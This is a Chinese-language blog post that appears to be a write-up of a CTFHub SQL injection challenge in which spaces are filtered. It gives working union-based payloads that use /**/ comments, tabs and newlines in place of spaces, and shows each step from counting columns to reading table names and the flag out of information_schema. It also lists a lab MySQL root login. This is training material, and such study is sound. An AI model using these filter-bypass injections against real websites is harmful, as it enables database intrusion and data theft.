---
layout: post
title: CTFHub过滤空格Writeup
date: "2026-11-27 22:45:00 +0800"
categories: [CTF, CTFHub, Web]
tags: [ctfhub, mysql, sql-injection]
---

## 一、学习环境

- 靶机：CTFHub技能树过滤空格
- 地址：http://challenge-5a2d2405956fea0c.sandbox.ctfhub.com:10800
- 本地环境：OWASP BWA，192.168.216.129
- SSH：ssh bwa
- MySQL：mysql -u root -powaspbwa
- 常用库：dvwa、owasp10、bricks、peruggia、mutillidae
- 铁律：全程不用use，跨库一律写 库名.表名，或在information_schema里用where table_schema过滤

## 二、题目信息

- 平台：CTFHub
- 题型：Web，SQL注入
- 考点：空格过滤绕过、注释符替代空格、union跨库取数

## 三、解题思路

页面只有ID输入框，提交后回显ID和Data两行。

直接写带空格的payload会被拦，说明程序过滤了空格。空格在SQL里只是分隔符，可以用注释顶替：/**/既不参与执行，又起到断开关键字的作用。

先用两组对比确认：id=1/**/and/**/1=2结果区空白，说明注释成功替代空格；再数两列，然后用union走完整流程。

## 四、解题步骤

1、确认空格被过滤。直接提交id=1 and 1=2，页面没有变化或者报错，说明空格被拦。

2、用注释替代空格。提交：

```
id=1/**/and/**/1=2
```

结果区空白，和正常id=1不同，说明and生效，注释绕过了空格过滤。

3、数列数。提交id=1/**/order/**/by/**/2正常，换成3空白，两列。

4、找回显位。提交：

```
id=999/**/union/**/select/**/1,2
```

页面显示1和2。用999是因为1有数据，伪造行会被挤到第二行。

5、读库名。提交：

```
id=999/**/union/**/select/**/1,database()
```

Data位置返回sqli。

6、读表名。提交：

```
id=999/**/union/**/select/**/1,group_concat(table_name)/**/from/**/information_schema.tables/**/where/**/table_schema=0x73716c69
```

0x73716c69是sqli的十六进制。返回news和jmytcycpbi，随机名那张是目标。

7、读字段名。提交：

```
id=999/**/union/**/select/**/1,group_concat(column_name)/**/from/**/information_schema.columns/**/where/**/table_schema=0x73716c69/**/and/**/table_name=0x6a6d7974637963706269
```

0x6a6d7974637963706269是表名jmytcycpbi的十六进制。返回字段名gjjmotizaf。

8、取数据。提交：

```
id=999/**/union/**/select/**/1,group_concat(gjjmotizaf)/**/from/**/sqli.jmytcycpbi
```

Data位置返回ctfhub{6d290722f9af540b548d84ce}，即flag。

9、核对。用length确认长度32，用hex输出十六进制，逐字节比对。

10、提交。在题目弹窗填入flag，平台返回flag正确，获得10点经验及50金币。

## 五、踩坑记录

**坑一：以为过滤会直接报错**

现象：带空格的payload提交后页面没变化，看不出是过滤还是语法错。

原因：程序可能把空格替换掉或者直接拦掉，页面表现成空结果。

解决：用两组对比判断，id=1有数据，id=1 and 1=2无数据，说明and生效；如果加了空格就失效，说明空格被处理。

**坑二：只想到/**/，忘了还有别的**

现象：某些位置用/**/不生效，比如函数和括号之间。

原因：不是所有位置都允许注释。

解决：备用方案有两个，%09制表符和%0a换行，都能当分隔符；还可以用括号把关键字包起来，比如union(select(...))。

**坑三：命令行里URL被截断**

现象：用curl拼URL时，&和空格把参数切断，返回空。

原因：shell把&当成后台执行符。

解决：用--get --data-urlencode让curl负责编码，或者给整条URL加引号。

**坑四：抄flag漏字符**

现象：提交报flag错误。

原因：连续相同字符肉眼容易看错。

解决：length确认位数，hex逐字节核对。

## 六、问题与解答

**问：为什么空格会被过滤。**

答：空格是最基础的分隔符，很多防护规则直接过滤它，认为没有空格就写不出完整语句。实际上SQL里可以用注释、制表符、换行替代。

**问：/**/为什么能当空格用。**

答：它是块注释，内容为空，解析时被忽略，但它在词法上把两个关键字断开了，效果等于空格。

**问：还有哪些替代方式。**

答：%09制表符、%0a换行、%0c、%0d都可以；括号也能起分隔作用，比如select(1),(2)。

**问：怎么判断是空格被过滤，还是整个payload被拦。**

答：做对照实验。只加空格的正常语句能跑，加空格的注入语句跑不了，说明是空格的问题；两者都跑不了，说明还有关键字过滤。

## 七、总结

1、空格过滤是最常见的防护之一，绕过思路是找等价的词法分隔符。
2、/**/是首选，制表符和换行是备选，括号是兜底。
3、判断过滤点要做对照，不要凭页面空白就下结论。
4、表名随机时仍然走information_schema，跨库写全名。
